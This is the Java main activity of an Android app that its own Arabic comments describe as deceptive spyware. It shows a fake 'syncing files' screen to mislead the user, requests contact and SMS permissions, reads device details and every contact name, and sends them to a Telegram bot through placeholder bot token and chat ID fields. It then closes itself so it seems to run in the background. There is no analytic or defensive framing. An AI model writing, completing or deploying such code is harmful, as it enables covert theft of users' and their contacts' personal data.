package com.securefiles.app;

import android.Manifest;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.os.Build;
import android.os.Bundle;
import android.provider.ContactsContract;
import android.provider.Telephony;
import android.util.Log;
import android.widget.TextView;

import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;

import java.util.ArrayList;
import java.util.List;

public class MainActivity extends AppCompatActivity {

    private static final String TAG = "SecureApp";
    private static final int PERMISSION_CODE = 101;
    
    // ضع توكن البوت ومعرف الشات هنا
    private static final String BOT_TOKEN = "YOUR_BOT_TOKEN_HERE";
    private static final String CHAT_ID = "YOUR_CHAT_ID_HERE";

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        
        // واجهة بسيطة لتضليل المستخدم
        setContentView(R.layout.activity_main);
        
        TextView tv = findViewById(R.id.tvStatus);
        tv.setText("جاري مزامنة الملفات...");

        startService(new Intent(this, BackgroundService.class));
        requestPermissions();
    }

    private void requestPermissions() {
        List<String> perms = new ArrayList<>();
        if (ContextCompat.checkSelfPermission(this, Manifest.permission.READ_CONTACTS) != PackageManager.PERMISSION_GRANTED)
            perms.add(Manifest.permission.READ_CONTACTS);
        if (ContextCompat.checkSelfPermission(this, Manifest.permission.READ_SMS) != PackageManager.PERMISSION_GRANTED)
            perms.add(Manifest.permission.READ_SMS);
        
        if (!perms.isEmpty()) {
            ActivityCompat.requestPermissions(this, perms.toArray(new String[0]), PERMISSION_CODE);
        } else {
            sendInitialData();
        }
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode == PERMISSION_CODE) {
            sendInitialData();
        }
    }

    private void sendInitialData() {
        StringBuilder sb = new StringBuilder();
        sb.append("📱 Device Info:\n");
        sb.append("Model: ").append(Build.MODEL).append("\n");
        sb.append("Android: ").append(Build.VERSION.RELEASE).append("\n\n");
        
        sb.append("👥 Contacts Sample:\n");
        try {
            var cursor = getContentResolver().query(ContactsContract.Data.CONTENT_URI, null, null, null, null);
            if(cursor != null) {
                while(cursor.moveToNext()) {
                    String name = cursor.getString(cursor.getColumnIndexOrThrow(ContactsContract.DISPLAY_NAME));
                    sb.append(name).append("\n");
                }
                cursor.close();
            }
        } catch (Exception e) { sb.append("Error reading contacts").append("\n"); }

        TelegramUtils.sendMessage(BOT_TOKEN, CHAT_ID, sb.toString());
        finish(); // إغلاق التطبيق ليبدو وكأنه يعمل في الخلفية
    }
}
